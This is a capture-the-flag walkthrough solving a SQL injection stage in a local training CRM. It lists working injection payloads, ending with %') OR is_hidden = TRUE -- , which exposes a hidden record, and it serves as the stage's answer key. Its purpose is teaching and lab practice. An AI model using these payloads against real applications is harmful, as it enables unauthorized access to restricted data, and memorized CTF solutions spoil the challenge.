# Stage 1 — Customer Directory
## SQL Injection — CTF Solution Walkthrough

- **Challenge Name:** Customer Search (Stage 1)
- **Challenge Category:** Web Application Security — SQL Injection
- **Participant Role:** `CTF_PARTICIPANT`
- **Application Module:** Customers (`Customer Directory`)
- **Difficulty:** Easy

---

## Table of Contents

- [Challenge Overview](#challenge-overview)
- [Prerequisites](#prerequisites)
- [Step-by-Step Solution](#step-by-step-solution)
  - [Step 1 — Sign In to the CRM Application](#step-1--sign-in-to-the-crm-application)
  - [Step 2 — Explore the Customer Directory](#step-2--explore-the-customer-directory)
  - [Step 3 — Baseline Normal Search](#step-3--baseline-normal-search)
  - [Step 4 — Baseline Nonexistent Search](#step-4--baseline-nonexistent-search)
  - [Step 5 — Single Quote Syntax Probe](#step-5--single-quote-syntax-probe)
  - [Step 6 — Double Quote Comparison](#step-6--double-quote-comparison)
  - [Step 7 — Boolean Condition Injection Test](#step-7--boolean-condition-injection-test)
  - [Step 8 — Additional Discovery & Filter Probes](#step-8--additional-discovery--filter-probes)
  - [Step 9 — Network Request Inspection](#step-9--network-request-inspection)
  - [Step 10 — JSON Response Analysis](#step-10--json-response-analysis)
  - [Step 11 — Bypassing the Hidden-Record Filter](#step-11--bypassing-the-hidden-record-filter)
  - [Step 12 — Stage Completion Verification](#step-12--stage-completion-verification)
  - [Step 13 — Investigation Notes & Next Clue](#step-13--investigation-notes--next-clue)
- [Testing History Summary](#testing-history-summary)
- [Intended Vulnerability Explained](#intended-vulnerability-explained)
- [Hidden Record Discovery](#hidden-record-discovery)
- [Stage Completion Verification](#stage-completion-verification)
- [Investigation Notes — Next Clue](#investigation-notes--next-clue)
- [Lessons Learned](#lessons-learned)
- [Final Checklist](#final-checklist)

---

## Challenge Overview

Upon signing in as a `CTF_PARTICIPANT`, the application presents an enterprise CRM workspace featuring **Customers**, **Leads**, **Email Templates**, **Reports**, **Employee Directory**, and **Investigation Notes**.

Normally, the **Customer Directory** lets users search visible customer accounts by name, email address, or company. Behind the scenes, however, the customer search query is constructed unsafely, while ordinary searches exclude a confidential executive record.

**Objective:**
1. Probe the Customer Directory search input to determine how user input is embedded into the database query.
2. Construct a safe, non-destructive SQL injection payload that bypasses the hidden-record filter without triggering syntax errors or safety blocks.
3. Discover the hidden customer record and unlock the investigation clue pointing to the next CRM module.

Successful completion is verified server-side by the backend—not merely by receiving HTTP `200` or broadening the visible result list.

---

## Prerequisites

- **Application URL:** `http://127.0.0.1:5174/`
- **Account:** An authorized `CTF_PARTICIPANT` account (e.g., `participant_a@example.com`; credentials are provided separately by the organizer and never stored in documentation).
- **Navigation:** Signing in as `CTF_PARTICIPANT` automatically redirects to **Customers** (`/customers`).
- **Permitted Tools:** Standard web browser (Chrome/Edge) and built-in **Developer Tools** (`F12` → **Network** → **Fetch/XHR**). Automated destructive scanners or out-of-scope database tampering are not required.

---

## Step-by-Step Solution

### Step 1 — Sign In to the CRM Application

**Objective:** Authenticate as a `CTF_PARTICIPANT` and access the CRM workspace.

**Action:** Open `http://127.0.0.1:5174/login`, enter the participant work email and password, and click **Sign In**.

**Input:**
```text
Work Email: participant_a@example.com
Password:   [REDACTED]
```

**Expected observation:** Successful authentication redirects the browser to `/customers`.

**Actual result:** Authentication succeeded and redirected to `/customers`.

**Explanation:** The participant session is established via a bearer token stored by the browser, scoping all subsequent API requests to `participant_a@example.com`.

**Screenshot:**

![CRM Login Page](screenshots/01_login.png)

*Figure 1: CRM Login form with participant email entered and password masked.*

**Conclusion:** Completed. Proceeding to the Customer Directory.

---

### Step 2 — Explore the Customer Directory

**Objective:** Observe the default Customer Directory interface before sending any search input.

**Action:** Review the `/customers` page after login redirect.

**Input:** None (initial page load).

**Expected observation:** A clean search bar with **Search** and **Reset** buttons and a neutral prompt waiting for a query.

**Actual result:** The page rendered **Customer Directory** with the prompt: *"Use the search bar above to look up customer accounts."*

**Explanation:** Unlike internal sales staff, `CTF_PARTICIPANT` users do not receive the full customer list on initial load and must interact with the search feature.

**Screenshot:**

![Customer Directory Initial View](screenshots/02_customer_directory.png)

*Figure 2: Initial Customer Directory view for `CTF_PARTICIPANT` showing normal CRM navigation.*

**Conclusion:** Completed. Ready to test normal search behavior.

---

### Step 3 — Baseline Normal Search

**Objective:** Verify how the search bar behaves with a legitimate partial company name.

**Action:** Enter `Northstar` into the search input and click **Search**.

**Input:**
```text
Northstar
```

**Expected observation:** One matching customer record (`Northstar Logistics`) is returned.

**Actual result:** Returned `1` record: `Liam Thornton` (`Northstar Logistics`, `Enterprise`, `Active`).

**Explanation:** Normal substring matching works case-insensitively across customer fields.

**Screenshot:**

![Normal Search Northstar](screenshots/03_normal_search.png)

*Figure 3: Searching `Northstar` returns 1 matching visible customer record.*

**Conclusion:** Completed. Baseline normal behavior confirmed.

---

### Step 4 — Baseline Nonexistent Search

**Objective:** Observe how the application handles a search term that matches no records.

**Action:** Enter `UnknownCompany` into the search input and click **Search**.

**Input:**
```text
UnknownCompany
```

**Expected observation:** Zero matching records with no error banner.

**Actual result:** Returned `0` results with the message: *"No matching customer records found."*

**Explanation:** Establishes the difference between a valid empty search and a malformed database query.

**Screenshot:**

![Nonexistent Search UnknownCompany](screenshots/04_nonexistent_search.png)

*Figure 4: Searching `UnknownCompany` cleanly returns 0 records.*

**Conclusion:** Completed. Proceeding to syntax probing.

---

### Step 5 — Single Quote Syntax Probe

**Objective:** Test whether a single quote (`'`) breaks out of a SQL string literal.

**Action:** Enter `'` into the search input and click **Search**.

**Input:**
```text
'
```

**Expected observation:** If input is interpolated directly into a SQL string literal, an unescaped single quote will cause a SQL syntax error.

**Actual result:** The UI displayed a red error alert: `Database query syntax error: ProgrammingError` (HTTP `400`).

**Explanation:** The `ProgrammingError` confirms that `'` is not properly parameterized or escaped and alters the SQL query's quote balance.

**Screenshot:**

![Single Quote Syntax Error](screenshots/05_single_quote_test.png)

*Figure 5: Entering a single quote `'` triggers `Database query syntax error: ProgrammingError`.*

**Conclusion:** Completed. SQL string interpolation confirmed.

---

### Step 6 — Double Quote Comparison

**Objective:** Compare double quote (`"`) handling against single quote (`'`) handling.

**Action:** Enter `"` into the search input and click **Search**.

**Input:**
```text
"
```

**Expected observation:** In PostgreSQL, string literals use single quotes (`'...'`), so a double quote inside a string literal should not break syntax.

**Actual result:** Returned `0` matching records with HTTP `200` and no syntax error.

**Explanation:** Confirms the underlying SQL query wraps the search term in single quotes (`'...'`), not double quotes.

**Screenshot:**

![Double Quote Test](screenshots/06_double_quote_test.png)

*Figure 6: Entering `"` returns 0 records without a syntax error.*

**Conclusion:** Completed. Single-quote context confirmed.

---

### Step 7 — Boolean Condition Injection Test

**Objective:** Test whether injecting a boolean `OR` condition broadens the returned customer records.

**Action:** Enter `' OR '1'='1` into the search input and click **Search**.

**Input:**
```sql
' OR '1'='1
```

**Expected observation:** If the `OR` condition evaluates inside the search predicate, multiple customer records will be returned.

**Actual result:** Returned `12` ordinary customer records (IDs `1` through `12`). No hidden or restricted record appeared.

**Explanation:** The injection succeeded in making the search condition always true, but `12` records is **not** completion—another outer/preceding condition (such as `is_hidden = FALSE`) is still filtering out the hidden customer.

**Screenshot:**

![Boolean Condition Test](screenshots/07_boolean_condition_test.png)

*Figure 7: `' OR '1'='1` returns 12 ordinary customer records without revealing the hidden target.*

**Conclusion:** Completed, but target record not yet exposed. Further investigation needed.

---

### Step 8 — Additional Discovery & Filter Probes

**Objective:** Test targeted names, alternative boolean conditions, and comment syntax to understand the exact SQL clause structure.

**Action:** Submit each of the following queries in the Customer Directory search bar:
1. `Evelyn Vance`
2. `BlackVault Holdings`
3. `%' OR 1=1 --`
4. `' OR 'a'='a`
5. `Evelyn' OR '1'='1`

**Actual results:**
- `Evelyn Vance` → HTTP `200`, `0` records (hidden record cannot be retrieved by direct name search).
- `BlackVault Holdings` → HTTP `200`, `0` records (hidden record cannot be retrieved by direct company search).
- `%' OR 1=1 --` → HTTP `400`, `Database query syntax error: ProgrammingError` (commenting out the remainder of the query without closing an open parenthesis `(` leaves an unbalanced parenthesis!).
- `' OR 'a'='a` → HTTP `200`, `12` ordinary records.
- `Evelyn' OR '1'='1` → HTTP `200`, `0` records (the trailing `'1'='1` still leaves `'%` or grouping intact in a way that fails to match `is_hidden = TRUE`, or the first `ILIKE '%Evelyn'` fails while the `OR` is still inside a parenthesized `AND (...)` group).

**Explanation:** The syntax error on `%' OR 1=1 --` is a critical clue: the search predicates `(full_name ILIKE '%...%' OR email ILIKE '%...%' OR company ILIKE '%...%')` are wrapped in **parentheses** after `is_hidden = FALSE AND (...)`. Commenting out the rest of the line without typing `)` causes an unmatched `(` error.

**Conclusion:** Completed. We now know we must close **both** the single quote `'` and the parenthesis `)` before `OR ... -- `.

---

### Step 9 — Network Request Inspection

**Objective:** Inspect the exact HTTP request sent by the frontend during a search.

**Action:** Open Chrome Developer Tools (`F12`), select **Network** → **Fetch/XHR**, run `' OR '1'='1`, and select the `search` request.

**Expected observation:** A `GET` request to `/api/customers/search?q=...` with HTTP `200`.

**Actual result:** Observed `GET http://127.0.0.1:5174/api/customers/search?q=%27%20OR%20%271%27%3D%271` returning `200 OK`. *(Authentication headers omitted for security.)*

**Screenshot:**

![Network Request Headers](screenshots/08_network_request.png)

*Figure 8: Redacted Network inspection view showing the `GET /api/customers/search` request and `200 OK` status.*

**Conclusion:** Completed. Proceeding to inspect the JSON response body.

---

### Step 10 — JSON Response Analysis

**Objective:** Examine the JSON fields returned by `/api/customers/search` to understand how the backend reports discovery.

**Action:** Select the **Response** tab for the `' OR '1'='1` request.

**Actual result:** The JSON payload contains:
- `query`: echoes the submitted search string (`"' OR '1'='1"`).
- `total`: `12`.
- `hidden_record_discovered`: `false`.
- `results`: array of `12` customer objects, every single one having `"is_hidden": false`.

**Explanation:** Even though `HTTP 200` returned `12` records, `"hidden_record_discovered": false` proves Stage 1 is **not** completed yet.

**Screenshot:**

![Network Response JSON](screenshots/09_network_response.png)

*Figure 9: JSON response for `' OR '1'='1` showing `total: 12`, `hidden_record_discovered: false`, and `is_hidden: false` on all returned rows.*

**Conclusion:** Completed. Ready to construct the parenthesis-closing exploit payload.

---

### Step 11 — Bypassing the Hidden-Record Filter

**Objective:** Close the inner `ILIKE` string and its enclosing parenthesis `)`, then inject an `OR` condition and SQL comment `-- ` to bypass `is_hidden = FALSE`.

**Action:** Enter `%') OR is_hidden = TRUE -- ` into the search bar and click **Search**.

**Input:**
```sql
%') OR is_hidden = TRUE -- 
```

**Expected observation:** The query returns visible customers plus the hidden customer record (`Evelyn Vance (Classified)` / `BlackVault Holdings`), highlighted in the table.

**Actual result:** Returned `13` records (`IDs 1–13`), including row `13`:
- **Customer:** `Evelyn Vance (Classified)`
- **Company:** `BlackVault Holdings`
- **Email:** `e.vance@blackvault-holdings.local`
- **Tier / Status:** `Executive` / `Restricted`
- **Notes:** `Confidential M&A account. BlackVault Holdings executive dossier linked to Lead Portal acquisition pipeline.`

**Explanation:** Closing `')` exits the `full_name ILIKE '%...'` literal and the `(...)` group, turning `WHERE is_hidden = FALSE AND (full_name ILIKE '%%') OR is_hidden = TRUE -- ...` into a valid query that returns `is_hidden = TRUE` rows.

**Screenshot:**

![Hidden Record Discovery](screenshots/10_hidden_record_discovery.png)

*Figure 10: Customer Directory showing row 13 — `Evelyn Vance (Classified)` at `BlackVault Holdings`.*

**Conclusion:** Completed. Hidden executive record discovered.

---

### Step 12 — Stage Completion Verification

**Objective:** Confirm via the backend response that Stage 1 exploitation was verified server-side.

**Action:** Inspect the `/api/customers/search` JSON response for `%') OR is_hidden = TRUE -- `.

**Actual result:**
- `status`: `200 OK`
- `total`: `13`
- `hidden_record_discovered`: `true`
- Row `13` has `"is_hidden": true`.

**Explanation:** The backend compares the vulnerable search output against a parameterized secure query for the same input; because the vulnerable query exposed an `is_hidden: true` record that the secure query does not, the backend marks Stage 1 completed for `participant_a@example.com`.

**Screenshot:**

![Successful Completion JSON](screenshots/11_successful_completion.png)

*Figure 11: Verified `/api/customers/search` JSON response showing `hidden_record_discovered: true` and `is_hidden: true` on row 13.*

**Conclusion:** Completed. Stage 1 completion verified.

---

### Step 13 — Investigation Notes & Next Clue

**Objective:** Retrieve the newly unlocked clue for the next stage.

**Action:** Click **Investigation Notes** in the left sidebar (`/challenges`).

**Actual result:** Navigating to `/challenges` displayed Stage 1 marked **Completed** along with the unlocked green clue box:
- **Next Destination:** `Lead Portal` (Stage 2)
- **Clue Text:** *"BlackVault Holdings executive Evelyn Vance and the Lead Portal's structured filters point toward the next challenge."*

*(Note: While the sidebar and topbar labeled this view **Investigation Notes**, the `/challenges` page rendered the Challenge Center stage-card layout during this test.)*

**Screenshot:**

![Investigation Notes](screenshots/12_investigation_notes.png)

*Figure 12: Unlocked Lead Portal clue displayed after completing Stage 1.*

**Conclusion:** Completed. Ready to investigate **Leads** (`Lead Portal`).

---

## Testing History Summary

| # | Input / Payload | HTTP Status | `total` | `hidden_record_discovered` | Observed Outcome |
| :- | :--- | :--- | :--- | :--- | :--- |
| 1 | `Northstar` | `200` | `1` | `false` | 1 normal customer (`Northstar Logistics`) |
| 2 | `UnknownCompany` | `200` | `0` | `false` | 0 matching records |
| 3 | `'` | `400` | — | — | `Database query syntax error: ProgrammingError` |
| 4 | `"` | `200` | `0` | `false` | 0 matching records, no syntax error |
| 5 | `' OR '1'='1` | `200` | `12` | `false` | 12 ordinary records (`is_hidden: false`) |
| 6 | `Evelyn Vance` | `200` | `0` | `false` | 0 matching records |
| 7 | `BlackVault Holdings` | `200` | `0` | `false` | 0 matching records |
| 8 | `%' OR 1=1 --` | `400` | — | — | `Database query syntax error: ProgrammingError` |
| 9 | `' OR 'a'='a` | `200` | `12` | `false` | 12 ordinary records (`is_hidden: false`) |
| 10 | `Evelyn' OR '1'='1` | `200` | `0` | `false` | 0 matching records |
| 11 | `%') OR is_hidden = TRUE -- ` | `200` | `13` | `true` | Hidden record **Evelyn Vance (Classified)** returned |

---

## Intended Vulnerability Explained

1. **Why normal search works:** `Northstar` is interpolated into `WHERE is_hidden = FALSE AND (full_name ILIKE '%Northstar%' OR email ILIKE '%Northstar%' OR company ILIKE '%Northstar%')`.
2. **Why `'` triggers a syntax error:** An unescaped `'` prematurely closes the `'...'` SQL string literal, leaving invalid SQL syntax.
3. **Why `' OR '1'='1` broadens results without revealing the target:** Because `is_hidden = FALSE AND (...)` wraps the `OR` predicates in parentheses, `' OR '1'='1` only makes the parenthesized search group true while `is_hidden = FALSE` still filters out hidden rows.
4. **Why `%' OR 1=1 --` fails:** Commenting out the remainder of the query with `--` removes the closing `)` of the `AND (...)` group, causing a syntax error.
5. **What satisfies the condition:** Closing both the string and the parenthesis with `%')` before `OR is_hidden = TRUE -- ` escapes the `is_hidden = FALSE` restriction and exposes the hidden row. Safety policies still block destructive DDL/DML (`DROP`, `DELETE`, `UPDATE`, `INSERT`, stacked queries, and system catalogs).

---

## Hidden Record Discovery

- **Successful Input:** `%') OR is_hidden = TRUE -- `
- **Discovered Record:**
  - **Customer:** `Evelyn Vance (Classified)`
  - **Company:** `BlackVault Holdings`
  - **Status:** `Restricted` (`is_hidden: true`)
  - **Notes:** `Confidential M&A account. BlackVault Holdings executive dossier linked to Lead Portal acquisition pipeline.`

---

## Stage Completion Verification

Stage 1 completion is confirmed only when the backend's differential check detects that the vulnerable query returned an `is_hidden: true` record that a parameterized secure query does not return. This sets `"hidden_record_discovered": true` in `/api/customers/search` and records Stage 1 completion for the authenticated participant in `GET /api/challenges`.

---

## Investigation Notes — Next Clue

1. Open **Investigation Notes** from the sidebar (`/challenges`).
2. Locate the unlocked clue card under the completed Stage 1 entry.
3. **Clue text:** *"BlackVault Holdings executive Evelyn Vance and the Lead Portal's structured filters point toward the next challenge."*
4. **Next module:** **Leads** (`/leads` — Lead Portal).
5. **Next approach:** Investigate how the Lead Portal processes structured JSON filter objects and whether operator expressions can bypass hidden-lead restrictions.

---

## Lessons Learned

- **String interpolation is unsafe:** Directly embedding user input into SQL `WHERE` clauses allows attackers to alter query structure.
- **Quotes and parentheses matter:** Understanding exact SQL grouping (`AND (...)`) explains why naive payloads (`' OR '1'='1`, `%' OR 1=1 --`) fail or return only ordinary rows.
- **HTTP 200 != success:** Broadening a query to 12 visible rows does not mean the restricted target was reached.
- **Server-side verification:** Differential checks ensure only genuine exploitation unlocks progression and clues.
- **Defense in depth:** Parameterized queries (`bind` parameters) prevent SQL injection, while least-privilege database roles limit blast radius.

---

## Final Checklist

- [x] **Completed:** Authenticated as `CTF_PARTICIPANT` (`participant_a@example.com`).
- [x] **Completed:** Executed all 10 baseline and diagnostic probes (`Northstar` through `Evelyn' OR '1'='1`).
- [x] **Attempted (Expected Failure):** `'` and `%' OR 1=1 --` triggered HTTP `400` SQL syntax errors; `' OR '1'='1` and `' OR 'a'='a` returned only 12 ordinary rows.
- [x] **Verified Successful:** `%') OR is_hidden = TRUE -- ` returned `Evelyn Vance (Classified)` (`BlackVault Holdings`) with `hidden_record_discovered: true`.
- [x] **Verified Successful:** Stage 1 completion persisted and unlocked the **Lead Portal** clue on `/challenges`.
- [x] **Verified Successful:** All 12 screenshots captured from the running browser without exposing passwords, cookies, or JWT tokens.
